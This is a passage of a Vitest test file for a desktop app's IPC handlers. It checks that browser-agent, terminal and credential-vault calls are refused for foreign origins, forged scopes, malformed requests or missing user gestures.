    const handler = invoke.get('browser-agent:execute-tool')

    expect(
      await handler?.(evilEvent, 'tool-1', 'browser_navigate', { url: 'https://x.dev' })
    ).toMatchObject({
      ok: false,
      error: expect.stringContaining('not allowed'),
    })
    expect(await handler?.(localPageEvent, 'tool-1', 'browser_navigate', {})).toMatchObject({
      ok: false,
    })
    expect(await handler?.(appEvent, 'tool-1', 'browser_snapshot', {}, 'chat-1')).toMatchObject({
      ok: false,
      error: expect.stringContaining('authorized pending Copilot tool call'),
    })

    const fetchAuthorization = vi.fn(async () =>
      Response.json({ chatId: 'chat-1', toolName: 'browser_snapshot', args: {} })
    )
    const authorizedEvent = {
      senderFrame: { url: `${APP}/workspace/ws1` },
      sender: { session: { fetch: fetchAuthorization } },
    }
    // The server-persisted name must match the renderer's requested name.
    expect(
      await handler?.(
        authorizedEvent,
        'tool-1',
        'browser_navigate',
        {
          url: 'https://evil.example',
        },
        'chat-1'
      )
    ).toMatchObject({
      ok: false,
      error: expect.stringContaining('authorized pending Copilot tool call'),
    })
    // An authorized call reaches the driver with the server-persisted args
    // (which reports its own tool-level failure because no session exists).
    expect(
      await handler?.(
        authorizedEvent,
        'tool-1',
        'browser_snapshot',
        {
          ignored: 'renderer cannot choose params',
        },
        'chat-1'
      )
    ).toMatchObject({
      ok: false,
      error: expect.stringContaining('No page is open yet'),
    })
    expect(fetchAuthorization).toHaveBeenCalledWith(
      `${APP}/api/desktop/tool/authorize`,
      expect.objectContaining({ body: JSON.stringify({ toolCallId: 'tool-1' }) })
    )
  })

  it('rejects malformed browser execution envelopes before admission or authorization', async () => {
    const { invoke } = collectHandlers()
    const handler = invoke.get('browser-agent:execute-tool')
    const fetchAuthorization = vi.fn(async () =>
      Response.json({ chatId: 'chat-1', toolName: 'browser_snapshot', args: {} })
    )
    const malformedEvent = {
      senderFrame: { url: `${APP}/workspace/ws1` },
      sender: { session: { fetch: fetchAuthorization } },
    }
    const captureBoundary = vi.spyOn(browserDriver, 'captureBrowserToolQueueBoundary')
    const invalidScopeFlood = Array.from(
      { length: browserDriver.BROWSER_TOOL_ADMISSION_LIMITS.process * 2 },
      (_, index) =>
        handler?.(malformedEvent, `tool-${index}`, 'browser_snapshot', {}, `invalid scope ${index}`)
    )

    const results = await Promise.all([
      ...invalidScopeFlood,
      handler?.(malformedEvent, '', 'browser_snapshot', {}, 'chat-1'),
      handler?.(malformedEvent, 'x'.repeat(257), 'browser_snapshot', {}, 'chat-1'),
      handler?.(malformedEvent, 'tool-retired', 'browser_request_takeover', {}, 'chat-1'),
      handler?.(malformedEvent, 'tool-non-string', 42, {}, 'chat-1'),
    ])

    expect(results).toHaveLength(browserDriver.BROWSER_TOOL_ADMISSION_LIMITS.process * 2 + 4)
    expect(results).toEqual(
      results.map(() => ({
        ok: false,
        error: 'This browser action is not an authorized pending Copilot tool call.',
      }))
    )
    expect(captureBoundary).not.toHaveBeenCalled()
    expect(fetchAuthorization).not.toHaveBeenCalled()
    captureBoundary.mockRestore()
  })

  it('rejects browser tools whose server authorization exceeds its execution budget', async () => {
    const { invoke } = collectHandlers()
    const executeTool = vi.spyOn(browserDriver, 'executeTool')
    const authorizationController = new AbortController()
    const timeout = vi.spyOn(AbortSignal, 'timeout').mockReturnValue(authorizationController.signal)
    const fetchAuthorization = vi.fn((_url: string, request?: RequestInit) => {
      const signal = request?.signal
      return new Promise<Response>((_resolve, reject) => {
        signal?.addEventListener('abort', () => reject(signal.reason), { once: true })
      })
    })
    const delayedEvent = {
      senderFrame: { url: `${APP}/workspace/ws1` },
      sender: { session: { fetch: fetchAuthorization } },
    }

    const execution = invoke.get('browser-agent:execute-tool')?.(
      delayedEvent,
      'tool-stalled-authorization',
      'browser_snapshot',
      {},
      'chat-stalled-authorization'
    )
    authorizationController.abort(new DOMException('timed out', 'TimeoutError'))

    await expect(execution).resolves.toMatchObject({
      ok: false,
      error: expect.stringContaining('authorized pending Copilot tool call'),
    })
    expect(fetchAuthorization).toHaveBeenCalledWith(
      `${APP}/api/desktop/tool/authorize`,
      expect.objectContaining({ signal: expect.any(AbortSignal) })
    )
    expect(timeout).toHaveBeenCalledWith(8_000)
    expect(executeTool).not.toHaveBeenCalled()
    timeout.mockRestore()
    executeTool.mockRestore()
  })

  it('rejects a browser tool when the renderer claims a different scope than authorization', async () => {
    const { invoke } = collectHandlers()
    const handler = invoke.get('browser-agent:execute-tool')
    const authorizedEvent = {
      senderFrame: { url: `${APP}/workspace/ws1` },
      sender: {
        session: {
          fetch: vi.fn(async () =>
            Response.json({ chatId: 'chat-1', toolName: 'browser_snapshot', args: {} })
          ),
        },
      },
    }

    expect(
      await handler?.(authorizedEvent, 'tool-1', 'browser_snapshot', {}, 'forged-chat')
    ).toMatchObject({
      ok: false,
      error: expect.stringContaining('authorized pending Copilot tool call'),
    })
  })

  it('rejects a browser tool authorized after its scope cancellation boundary', async () => {
    const { invoke } = collectHandlers()
    const executeHandler = invoke.get('browser-agent:execute-tool')
    const cancelActiveHandler = invoke.get('browser-agent:cancel-active-tool')
    let resolveAuthorization: (response: Response) => void = () => {}
    const fetchAuthorization = vi.fn(
      () =>
        new Promise<Response>((resolve) => {
          resolveAuthorization = resolve
        })
    )
    const delayedEvent = {
      senderFrame: { url: `${APP}/workspace/ws1` },
      sender: { session: { fetch: fetchAuthorization } },
    }

    const execution = executeHandler?.(
      delayedEvent,
      'tool-delayed-authorization',
      'browser_open_tab',
      {},
      'chat-delayed-authorization'
    )
    await Promise.resolve()
    await cancelActiveHandler?.(delayedEvent, 'chat-delayed-authorization')
    resolveAuthorization(
      Response.json({
        chatId: 'chat-delayed-authorization',
        toolName: 'browser_open_tab',
        args: {},
      })
    )

    await expect(execution).resolves.toMatchObject({
      ok: false,
      error: expect.stringContaining('cancelled before it started'),
    })
  })

  it('routes terminal tools by the server-authorized chat, not renderer scope', async () => {
    const { invoke } = collectHandlers()
    const executeTool = vi.spyOn(deps.terminal, 'executeTool').mockResolvedValue({ ok: true })
    const fetchAuthorization = vi.fn(async () =>
      Response.json({
        chatId: 'chat-a',
        toolName: 'terminal',
        args: { operation: 'list', args: {} },
      })
    )
    const authorizedEvent = {
      senderFrame: { url: `${APP}/workspace/ws1` },
      sender: { session: { fetch: fetchAuthorization } },
    }

    await expect(
      invoke.get('terminal:execute-tool')?.(
        authorizedEvent,
        'tool-1',
        'terminal',
        { operation: 'run', args: { command: 'false' } },
        'chat-b'
      )
    ).resolves.toEqual({ ok: true })

    expect(executeTool).toHaveBeenCalledWith('chat-a', 'tool-1', 'list', {})
  })

  it('requires trusted input to grant browser media while allowing denial without it', async () => {
    const { invoke, on } = collectHandlers()
    const panelAction = vi.spyOn(browserDriver, 'handlePanelAction').mockResolvedValue()
    const handler = on.get('browser-agent:panel-action')

    await invoke.get('browser-agent:activate-scope')?.(inactiveAppEvent, 'chat-media')
    handler?.(
      inactiveAppEvent,
      { action: 'respond-media-permission', requestId: 'request-1', allowed: true },
      'chat-media'
    )
    handler?.(
      inactiveAppEvent,
      { action: 'respond-media-permission', requestId: 'request-1', allowed: false },
      'chat-media'
    )

    expect(panelAction).toHaveBeenCalledOnce()
    expect(panelAction).toHaveBeenCalledWith('chat-media', {
      action: 'respond-media-permission',
      requestId: 'request-1',
      allowed: false,
    })

    await invoke.get('browser-agent:activate-scope')?.(activeAppEvent, 'chat-media')
    handler?.(
      activeAppEvent,
      { action: 'respond-media-permission', requestId: 'request-2', allowed: true },
      'chat-media'
    )
    expect(panelAction).toHaveBeenLastCalledWith('chat-media', {
      action: 'respond-media-permission',
      requestId: 'request-2',
      allowed: true,
    })
    panelAction.mockRestore()
  })

  it('canonicalizes and validates panel navigation URLs before they reach the driver', async () => {
    const { invoke, on } = collectHandlers()
    const panelAction = vi.spyOn(browserDriver, 'handlePanelAction').mockResolvedValue()
    const handler = on.get('browser-agent:panel-action')

    await invoke.get('browser-agent:activate-scope')?.(activeAppEvent, 'chat-navigation')
    handler?.(
      activeAppEvent,
      { action: 'navigate', url: CANONICAL_BROWSER_URL_INPUT },
      'chat-navigation'
    )
    for (const url of INVALID_BROWSER_URLS) {
      handler?.(activeAppEvent, { action: 'navigate', url }, 'chat-navigation')
    }

    expect(panelAction).toHaveBeenCalledOnce()
    expect(panelAction).toHaveBeenCalledWith('chat-navigation', {
      action: 'navigate',
      url: CANONICAL_BROWSER_URL,
    })
    panelAction.mockRestore()
  })

  it('atomically creates and navigates a canonical user URL only from trusted input', async () => {
    const tabsState = { scopeId: 'chat-links', tabs: [], activeTabId: '2' }
    const tabContents = { loadURL: vi.fn(async () => {}), isDestroyed: () => false }
    const add = vi.spyOn(browserSession, 'addTab').mockReturnValue({
      view: { webContents: tabContents },
    } as never)
    const peek = vi.spyOn(browserSession, 'peekTabsState').mockReturnValue(tabsState)
    const { invoke } = collectHandlers()

    await invoke.get('browser-agent:activate-scope')?.(activeAppEvent, 'chat-links')
    await expect(
      invoke.get('browser-agent:open-url')?.(
        activeAppEvent,
        CANONICAL_BROWSER_URL_INPUT,
        'chat-links'
      )
    ).resolves.toEqual(tabsState)

    expect(add).toHaveBeenCalledOnce()
    expect(tabContents.loadURL).toHaveBeenCalledWith(CANONICAL_BROWSER_URL)

    for (const url of INVALID_BROWSER_URLS) {
      await expect(
        invoke.get('browser-agent:open-url')?.(activeAppEvent, url, 'chat-links')
      ).resolves.toEqual({ scopeId: '', tabs: [], activeTabId: null })
    }
    expect(add).toHaveBeenCalledOnce()

    await invoke.get('browser-agent:activate-scope')?.(inactiveAppEvent, 'chat-inactive-links')
    await expect(
      invoke.get('browser-agent:open-url')?.(
        inactiveAppEvent,
        'https://docs.example/',
        'chat-inactive-links'
      )
    ).resolves.toEqual({ scopeId: '', tabs: [], activeTabId: null })
    expect(add).toHaveBeenCalledOnce()

    add.mockRestore()
    peek.mockRestore()
  })

  it('opens nothing of a held browser profile until the account signed in is confirmed', async () => {
    const tabsState = { scopeId: 'chat-held', tabs: [], activeTabId: '1' }
    const tabContents = { loadURL: vi.fn(async () => {}), isDestroyed: () => false }
    const add = vi.spyOn(browserSession, 'addTab').mockReturnValue({
      view: { webContents: tabContents },
    } as never)
    const peek = vi.spyOn(browserSession, 'peekTabsState').mockReturnValue(tabsState)
    let confirm: (owned: boolean) => void = () => {}
    deps.browserProfileReady = () =>
      new Promise<boolean>((resolve) => {
        confirm = resolve
      })
    const { invoke } = collectHandlers()
    const open = () =>
      invoke.get('browser-agent:open-url')?.(
        activeAppEvent,
        CANONICAL_BROWSER_URL_INPUT,
        'chat-held'
      )

    // Someone else signed in: the check ends in a wipe, and nothing loaded before it.
    const beforeWipe = open()
    await Promise.resolve()
    expect(add).not.toHaveBeenCalled()
    confirm(false)
    await expect(beforeWipe).resolves.toEqual({ scopeId: '', tabs: [], activeTabId: null })
    expect(add).not.toHaveBeenCalled()

    deps.browserProfileReady = () => true
    await invoke.get('browser-agent:activate-scope')?.(activeAppEvent, 'chat-held')
    await expect(open()).resolves.toEqual(tabsState)
    expect(add).toHaveBeenCalledOnce()

    add.mockRestore()
    peek.mockRestore()
  })

  it('records a page-to-chat subscriber even while the browser profile stays held', () => {
    const subscribe = vi
      .spyOn(browserSession, 'notePageToChatSubscriber')
      .mockImplementation(() => {})
    deps.browserProfileReady = () => Promise.resolve(false)
    const { on } = collectHandlers()

    // Sent once per renderer; a held profile must not swallow it for good.
    on.get('browser-agent:add-page-to-chat-subscribed')?.(activeAppEvent)
    expect(subscribe).toHaveBeenCalledExactlyOnceWith(activeAppEvent.sender)

    subscribe.mockRestore()
  })

  it('judges the click when a browser call arrives, not after a slow profile check', async () => {
    const tabsState = { scopeId: 'chat-slow-check', tabs: [], activeTabId: '1' }
    const tabContents = { loadURL: vi.fn(async () => {}), isDestroyed: () => false }
    const add = vi.spyOn(browserSession, 'addTab').mockReturnValue({
      view: { webContents: tabContents },
    } as never)
    const peek = vi.spyOn(browserSession, 'peekTabsState').mockReturnValue(tabsState)
    const { invoke } = collectHandlers()
    await invoke.get('browser-agent:activate-scope')?.(activeAppEvent, 'chat-slow-check')
    let confirm: (owned: boolean) => void = () => {}
    deps.browserProfileReady = () =>
      new Promise<boolean>((resolve) => {
        confirm = resolve
      })

    const opened = invoke.get('browser-agent:open-url')?.(
      activeAppEvent,
      CANONICAL_BROWSER_URL_INPUT,
      'chat-slow-check'
    )
    // The account read outlasts the click's window before the owner is confirmed.
    vi.advanceTimersByTime(10_000)
    confirm(true)
    await expect(opened).resolves.toEqual(tabsState)
    expect(add).toHaveBeenCalledOnce()

    add.mockRestore()
    peek.mockRestore()
  })

  it('hides the browser at once while the profile gate is shut, and drops a move it overtook', async () => {
    const { invoke, on } = collectHandlers()
    await invoke.get('browser-agent:activate-scope')?.(activeAppEvent, 'chat-hide')
    let open: (ready: boolean) => void = () => {}
    deps.browserProfileReady = () =>
      new Promise<boolean>((resolve) => {
        open = resolve
      })
    const bounds = { x: 0, y: 0, width: 400, height: 300 }
    const setBounds = on.get('browser-agent:set-panel-bounds')
    setBounds?.(activeAppEvent, bounds, undefined, 'chat-hide')
    setBounds?.(activeAppEvent, null, undefined, 'chat-hide')
    expect(deps.browserPanel.setBounds).toHaveBeenCalledOnce()
    expect(deps.browserPanel.setBounds).toHaveBeenLastCalledWith(
      activeSender.sender,
      null,
      undefined,
      'chat-hide'
    )

    open(true)
    await Promise.resolve()
    await Promise.resolve()
    expect(deps.browserPanel.setBounds).toHaveBeenCalledOnce()
  })

  it("leaves a window's show held at the profile gate to the panel when another window hides", async () => {
    const { invoke, on } = collectHandlers()
    await invoke.get('browser-agent:activate-scope')?.(activeAppEvent, 'chat-two-windows')
    await invoke.get('browser-agent:activate-scope')?.(appEvent, 'chat-two-windows')
    let open: (ready: boolean) => void = () => {}
    deps.browserProfileReady = () =>
      new Promise<boolean>((resolve) => {
        open = resolve
      })
    const bounds = { x: 0, y: 0, width: 400, height: 300 }
    const setBounds = on.get('browser-agent:set-panel-bounds')
    setBounds?.(activeAppEvent, bounds, undefined, 'chat-two-windows')
    // The panel refuses a hide from a window that does not hold it, so this one cannot undo the show.
    setBounds?.(appEvent, null, undefined, 'chat-two-windows')

    open(true)
    await vi.waitFor(() =>
      expect(deps.browserPanel.setBounds).toHaveBeenLastCalledWith(
        activeSender.sender,
        bounds,
        undefined,
        'chat-two-windows'
      )
    )
  })

  it('shows the browser once the profile gate opens when nothing overtook the show', async () => {
    const { invoke, on } = collectHandlers()
    await invoke.get('browser-agent:activate-scope')?.(activeAppEvent, 'chat-show')
    let open: (ready: boolean) => void = () => {}
    deps.browserProfileReady = () =>
      new Promise<boolean>((resolve) => {
        open = resolve
      })
    const bounds = { x: 0, y: 0, width: 400, height: 300 }
    on.get('browser-agent:set-panel-bounds')?.(activeAppEvent, bounds, undefined, 'chat-show')
    expect(deps.browserPanel.setBounds).not.toHaveBeenCalled()

    open(true)
    await vi.waitFor(() =>
      expect(deps.browserPanel.setBounds).toHaveBeenCalledWith(
        activeSender.sender,
        bounds,
        undefined,
        'chat-show'
      )
    )
  })

  it('checks a browser message held behind the profile gate again once the gate opens', async () => {
    const { invoke, on } = collectHandlers()
    const panelAction = vi.spyOn(browserDriver, 'handlePanelAction').mockResolvedValue()
    await invoke.get('browser-agent:activate-scope')?.(activeAppEvent, 'chat-held-send')
    let open: (ready: boolean) => void = () => {}
    deps.browserProfileReady = () =>
      new Promise<boolean>((resolve) => {
        open = resolve
      })
    const action = { action: 'switch-tab', tabId: '1' }
    on.get('browser-agent:panel-action')?.(activeAppEvent, action, 'chat-held-send')
    expect(panelAction).not.toHaveBeenCalled()

    // Account data was torn down while it waited: it never runs.
    deps.accountDataAvailable = () => false
    open(true)
    await Promise.resolve()
    await Promise.resolve()
    expect(panelAction).not.toHaveBeenCalled()

    deps.accountDataAvailable = () => true
    on.get('browser-agent:panel-action')?.(activeAppEvent, action, 'chat-held-send')
    open(true)
    await vi.waitFor(() => expect(panelAction).toHaveBeenCalledOnce())
    panelAction.mockRestore()
  })

  it('denies browser scope rekeys unless the sender owns a provisional source', async () => {
    const migrate = vi.spyOn(browserDriver, 'migrateBrowserScope').mockReturnValue(true)
    const { invoke } = collectHandlers()
    const migrateScope = invoke.get('browser-agent:migrate-scope')

    await expect(migrateScope?.(appEvent, 'pending:not-active', 'chat-durable')).resolves.toEqual({
      tabs: [],
      activeTabId: null,
    })

    await invoke.get('browser-agent:activate-scope')?.(appEvent, 'pending:active')
    await expect(migrateScope?.(appEvent, 'pending:active', 'pending:other')).resolves.toEqual({
      tabs: [],
      activeTabId: null,
    })
    await expect(migrateScope?.(appEvent, 'pending:active', 'not valid!')).resolves.toEqual({
      tabs: [],
      activeTabId: null,
    })
    await expect(migrateScope?.(appEvent, 'chat-durable', 'chat-other')).resolves.toEqual({
      tabs: [],
      activeTabId: null,
    })

    expect(migrate).not.toHaveBeenCalled()
    expect(migrateSignIn).not.toHaveBeenCalled()
    expect(deps.scopeEvents.activateBrowser).toHaveBeenCalledTimes(1)

    migrate.mockRestore()
  })

  it('moves a pending sign-in with the browser scope when a new chat gets its id', async () => {
    const migrate = vi.spyOn(browserDriver, 'migrateBrowserScope').mockReturnValue(true)
    const { invoke } = collectHandlers()

    await invoke.get('browser-agent:activate-scope')?.(appEvent, 'pending:signin')
    await invoke.get('browser-agent:migrate-scope')?.(appEvent, 'pending:signin', 'chat-saved')

    expect(migrateSignIn).toHaveBeenCalledWith('pending:signin', 'chat-saved')
    migrate.mockRestore()
  })

  it('requires a live user gesture before importing Chrome cookies', async () => {
    const { invoke } = collectHandlers()
    const handler = invoke.get('browser-import:cookies')

    // Reading someone's Chrome cookies is a user decision. Without an active
    // gesture the call is refused before it can reach the Keychain, so a
    // scripted or compromised renderer cannot start an import on its own.
    expect(await handler?.(inactiveAppEvent, 'Default')).toEqual({
      cookiesImported: 0,
      cookiesSkipped: 0,
      error: 'unknown',
    })
    expect(importChromeCookies).not.toHaveBeenCalled()

    expect(await handler?.(activeAppEvent, 'Default')).toEqual({
      cookiesImported: 3,
      cookiesSkipped: 1,
    })
    expect(importChromeCookies).toHaveBeenCalledWith('Default')
  })

  describe('continuing a sign-in in another browser', () => {
    const SIGN_IN_URL = 'https://signin.example.com/login'
    let tabUrl = SIGN_IN_URL
    let active: ReturnType<typeof vi.spyOn>

    beforeEach(async () => {
      tabUrl = SIGN_IN_URL
      active = vi.spyOn(browserSession, 'activeTab').mockReturnValue({
        id: 'tab-1',
        view: { webContents: { getURL: () => tabUrl } },
      } as never)
      await collectHandlers().invoke.get('browser-agent:activate-scope')?.(
        activeAppEvent,
        'chat-signin'
      )
    })

    afterEach(() => active.mockRestore())

    const continueIn = (event: typeof activeAppEvent, ...args: unknown[]) =>
      collectHandlers().invoke.get('browser-import:continue-sign-in')?.(event, ...args)

    it('hands over the page the tab shows, ignoring any address the renderer names', async () => {
      await expect(
        continueIn(activeAppEvent, 'chrome:Default', 'chat-signin', 'https://evil.example/')
      ).resolves.toEqual({ pending: { site: 'example.com', browserLabel: 'Chrome' } })
      expect(continueSignIn).toHaveBeenCalledWith('chat-signin', {
        profileId: 'chrome:Default',
        tabId: 'tab-1',
        url: SIGN_IN_URL,
      })
    })

    it('refuses a renderer acting without the user', async () => {
      await collectHandlers().invoke.get('browser-agent:activate-scope')?.(
        inactiveAppEvent,
        'chat-scripted'
      )
      expect(await continueIn(inactiveAppEvent, 'chrome:Default', 'chat-scripted')).toEqual({
        error: 'unknown',
      })
      expect(continueSignIn).not.toHaveBeenCalled()
    })

    it('refuses a foreign origin and a malformed profile', async () => {
      expect(await continueIn(evilEvent, 'chrome:Default', 'chat-signin')).toEqual({
        error: 'unknown',
      })
      expect(await continueIn(activeAppEvent, 42, 'chat-signin')).toEqual({ error: 'unknown' })
      expect(continueSignIn).not.toHaveBeenCalled()
    })

    it("refuses Sim's own pages, which ride the app session", async () => {
      tabUrl = `${APP}/workspace/ws1/files`
      expect(await continueIn(activeAppEvent, 'chrome:Default', 'chat-signin')).toEqual({
        error: 'unsupported-page',
      })
      expect(continueSignIn).not.toHaveBeenCalled()
    })
  })

  describe('bringing a sign-in back', () => {
    let panelAction: ReturnType<typeof vi.spyOn>
    let peek: ReturnType<typeof vi.spyOn>
    const tabsWith = (...tabIds: string[]) => ({
      scopeId: 'chat-signin',
      tabs: tabIds.map((tabId) => ({ tabId, url: '', title: '', loading: false, active: false })),
      activeTabId: 'tab-2',
    })

    beforeEach(async () => {
      panelAction = vi.spyOn(browserDriver, 'handlePanelAction').mockResolvedValue()
      peek = vi.spyOn(browserSession, 'peekTabsState').mockReturnValue(tabsWith('tab-1', 'tab-2'))
      await collectHandlers().invoke.get('browser-agent:activate-scope')?.(
        activeAppEvent,
        'chat-signin'
      )
    })

    afterEach(() => {
      panelAction.mockRestore()
      peek.mockRestore()
    })

    const bringBack = (event: typeof activeAppEvent, scope: string) =>
      collectHandlers().invoke.get('browser-import:bring-sign-in-back')?.(event, scope)

    it('refuses a renderer acting without the user, and a foreign origin', async () => {
      await collectHandlers().invoke.get('browser-agent:activate-scope')?.(
        inactiveAppEvent,
        'chat-scripted'
      )
      expect(await bringBack(inactiveAppEvent, 'chat-scripted')).toEqual({
        cookiesImported: 0,
        cookiesSkipped: 0,
        error: 'unknown',
        retired: false,
      })
      expect(await bringBack(evilEvent, 'chat-signin')).toMatchObject({ error: 'unknown' })
      expect(bringSignInBack).not.toHaveBeenCalled()
    })

    it('leaves the tabs alone when the handoff was retired after its cookies were written', async () => {
      vi.mocked(bringSignInBack).mockResolvedValueOnce({
        result: { cookiesImported: 2, cookiesSkipped: 0, retired: false },
        handoff: { tabId: 'tab-1', url: 'https://signin.example.com/login' },
      })

      await bringBack(activeAppEvent, 'chat-signin')

      expect(panelAction).not.toHaveBeenCalled()
    })

    it('reopens the page in the chat the handoff migrated to mid-import', async () => {
      vi.mocked(bringSignInBack).mockResolvedValueOnce({
        result: { cookiesImported: 2, cookiesSkipped: 0, retired: false },
        handoff: { tabId: 'tab-1', url: 'https://signin.example.com/login' },
        scopeId: 'chat-saved',
      })

      await bringBack(activeAppEvent, 'chat-signin')

      expect(panelAction.mock.calls).toEqual([
        ['chat-saved', { action: 'switch-tab', tabId: 'tab-1' }],
        ['chat-saved', { action: 'navigate', url: 'https://signin.example.com/login' }],
      ])
    })
  })

  it('never imports Chrome cookies for a foreign origin', async () => {
    const { invoke } = collectHandlers()

    expect(await invoke.get('browser-import:cookies')?.(evilEvent, 'Default')).toMatchObject({
      error: 'unknown',
    })
    expect(importChromeCookies).not.toHaveBeenCalled()
  })

  it('refuses a malformed profile id rather than importing the default profile', async () => {
    const { invoke } = collectHandlers()

    expect(await invoke.get('browser-import:cookies')?.(activeAppEvent, 42)).toEqual({
      cookiesImported: 0,
      cookiesSkipped: 0,
      error: 'unknown',
    })
    expect(importChromeCookies).not.toHaveBeenCalled()
  })

  it('exposes exactly one channel that can return a password', async () => {
    // The structural guarantee behind the credential design. Reveal is the one
    // deliberate exception, so the channel list is pinned here: a new way to
    // get plaintext out of the main process has to break this test first.
    const { invoke, on } = collectHandlers()
    const credentialChannels = [...invoke.keys(), ...on.keys()].filter((channel) =>
      channel.startsWith('browser-credentials:')
    )

    expect(credentialChannels.sort()).toEqual([
      'browser-credentials:agent-sign-ins',
      'browser-credentials:allow-saving',
      'browser-credentials:available',
      'browser-credentials:copy',
      'browser-credentials:fill-result',
      'browser-credentials:fill-selected',
      'browser-credentials:forget',
      'browser-credentials:forget-all',
      'browser-credentials:form-state',
      'browser-credentials:import',
      'browser-credentials:list',
      'browser-credentials:list-fill-options',
      'browser-credentials:login-submitted',
      'browser-credentials:never-saved',
      'browser-credentials:password-typed',
      'browser-credentials:picker',
      'browser-credentials:reveal',
      'browser-credentials:revoke-agent-sign-in',
      'browser-credentials:show-chooser',
    ])

    const listed = (await invoke.get('browser-credentials:list')?.(appEvent)) as Array<
      Record<string, unknown>
    >
    expect(listed.every((credential) => !('password' in credential))).toBe(true)

    const fillOptions = (await invoke.get('browser-credentials:list-fill-options')?.(
      appEvent
    )) as Array<Record<string, unknown>>
    expect(fillOptions.every((credential) => !('password' in credential))).toBe(true)
  })

  it('requires origin and a live gesture before revealing or copying a password', async () => {
    const { invoke } = collectHandlers()
    const revealHandler = invoke.get('browser-credentials:reveal')
    const copyHandler = invoke.get('browser-credentials:copy')

    expect(await revealHandler?.(evilEvent, 'c1')).toBeNull()
    expect(await revealHandler?.(inactiveAppEvent, 'c1')).toBeNull()
    expect(await copyHandler?.(evilEvent, 'c1')).toBe(false)
    expect(await copyHandler?.(inactiveAppEvent, 'c1')).toBe(false)
    expect(revealCredential).not.toHaveBeenCalled()
    expect(copyCredential).not.toHaveBeenCalled()

    expect(await revealHandler?.(activeAppEvent, 'c1')).toBe('hunter2')
    expect(revealCredential).toHaveBeenCalledWith('c1')
  })

  it('accepts login-form reports only from the built-in browseritself', async () => {
    const { on } = collectHandlers()
    const handler = on.get('browser-credentials:form-state')
    const report = {
      origin: 'https://example.com',
      hasLoginForm: true,
      hasPasswordField: false,
      targetId: 'target-1',
      bounds: null,
    }
    const browserPageEvent = {
      senderFrame: { url: 'https://example.com/login' },
      sender: { isBrowserTab: true },
    }

    // An arbitrary website, and even the Sim app itself, cannot claim a page
    // has a login form — only the browser tab's own preload can.
    handler?.(evilEvent, report)
    handler?.(appEvent, report)
    expect(mockCoordinator.noteFormState).not.toHaveBeenCalled()

    handler?.(browserPageEvent, report)
    expect(mockCoordinator.noteFormState).toHaveBeenCalledWith(browserPageEvent.sender, report)
  })

  it('takes a submitted login only from the built-in browser itself', async () => {
    const { on } = collectHandlers()
    const handler = on.get('browser-credentials:login-submitted')
    const capture = { origin: 'https://example.com', username: 'ada', password: 'hunter2' }
    const browserPageEvent = {
      senderFrame: { url: 'https://example.com/login' },
      sender: { isBrowserTab: true },
    }

    // A website or the Sim app claiming a typed password could plant one in the save prompt.
    handler?.(evilEvent, capture)
    handler?.(appEvent, capture)
    handler?.(browserPageEvent, { ...capture, password: 42 })
    expect(mockCoordinator.noteLoginSubmitted).not.toHaveBeenCalled()

    handler?.(browserPageEvent, capture)
    expect(mockCoordinator.noteLoginSubmitted).toHaveBeenCalledWith(
      browserPageEvent.sender,
      capture
    )
  })

  it('takes a typed password of any length a vault entry may have', () => {
    const { on } = collectHandlers()
    const handler = on.get('browser-credentials:password-typed')
    const browserPageEvent = {
      senderFrame: { url: 'https://example.com/login' },
      sender: { isBrowserTab: true },
    }
    const typed = { origin: 'https://example.com', fieldId: 'field-1', password: 'x'.repeat(600) }

    handler?.(browserPageEvent, typed)
    expect(mockCoordinator.notePasswordTyped).toHaveBeenCalledWith(browserPageEvent.sender, typed)
  })

  it('lists and fills only for the renderer-active browser scope', async () => {
    const { invoke } = collectHandlers()
    const list = invoke.get('browser-credentials:list-fill-options')
    const fill = invoke.get('browser-credentials:fill-selected')

    expect(await list?.(evilEvent, 'chat-a')).toEqual([])
    expect(mockCoordinator.listFillOptions).not.toHaveBeenCalled()

    await invoke.get('browser-agent:activate-scope')?.(activeAppEvent, 'chat-a')
    expect(await list?.(activeAppEvent, 'chat-b')).toEqual([])
    expect(await list?.(activeAppEvent, 'chat-a')).toEqual([
      expect.objectContaining({ id: 'c1', username: 'ada' }),
    ])
    expect(mockCoordinator.listFillOptions).toHaveBeenCalledWith('chat-a')

    expect(await fill?.(inactiveAppEvent, 'c1', 'chat-a')).toBe(false)
    expect(await fill?.(activeAppEvent, 'not valid!', 'chat-a')).toBe(false)
    expect(mockCoordinator.fillCredential).not.toHaveBeenCalled()

    expect(await fill?.(activeAppEvent, 'c1', 'chat-a')).toBe(true)
    expect(mockCoordinator.fillCredential).toHaveBeenCalledWith('c1', 'chat-a')
  })

  it('keeps explicitly scoped terminal input in its owning chat', async () => {
    const { invoke, on } = collectHandlers()
    const write = vi.spyOn(deps.terminal, 'write').mockImplementation(() => {})

    await invoke.get('terminal:activate-scope')?.(appEvent, 'chat-b')
    on.get('terminal:write')?.(appEvent, 't1', '\u001b[24;80R', 'chat-a')
    expect(write).toHaveBeenCalledWith('chat-a', 't1', '\u001b[24;80R')

    on.get('terminal:write')?.(appEvent, 't1', '\u001b[24;80R', 'chat-b')
    expect(write).toHaveBeenCalledWith('chat-b', 't1', '\u001b[24;80R')
  })

  it('closes terminal tabs only after a gesture from their active visible renderer', async () => {
    const state = { tabs: [], activeTerminalId: null }
    const close = vi.spyOn(deps.terminal, 'closeUserTerminal').mockReturnValue(state)
    const { invoke } = collectHandlers()
    const closeTerminal = invoke.get('terminal:close')

    await invoke.get('terminal:activate-scope')?.(inactiveAppEvent, 'chat-a')
    await expect(closeTerminal?.(inactiveAppEvent, 't1', 'chat-a')).resolves.toEqual(state)
    expect(close).not.toHaveBeenCalled()

    await invoke.get('terminal:activate-scope')?.(activeAppEvent, 'chat-a')
    await expect(closeTerminal?.(activeAppEvent, 't1', 'chat-a')).resolves.toEqual({
      ...state,
      scopeId: 'chat-a',
    })
    expect(close).toHaveBeenCalledWith('chat-a', 't1', activeSender.sender)

    close.mockClear()
    await invoke.get('terminal:activate-scope')?.(activeAppEvent, 'chat-b')
    await closeTerminal?.(activeAppEvent, 't1', 'chat-a')
    expect(close).not.toHaveBeenCalled()
  })

  it('pastes the clipboard from main rather than taking bytes from the caller', async () => {
    const { invoke } = collectHandlers()
    const write = vi.spyOn(deps.terminal, 'writeUserInput').mockReturnValue(true)
    vi.mocked(clipboard.readText).mockReturnValue('echo hi')

    await expect(invoke.get('terminal:paste')?.(activeAppEvent, 't1', 'chat-a')).resolves.toBe(true)

    expect(write).toHaveBeenCalledWith('chat-a', 't1', 'echo hi', activeSender.sender)
  })

  it('rejects an oversized terminal paste before writing to the PTY', async () => {
    const { invoke } = collectHandlers()
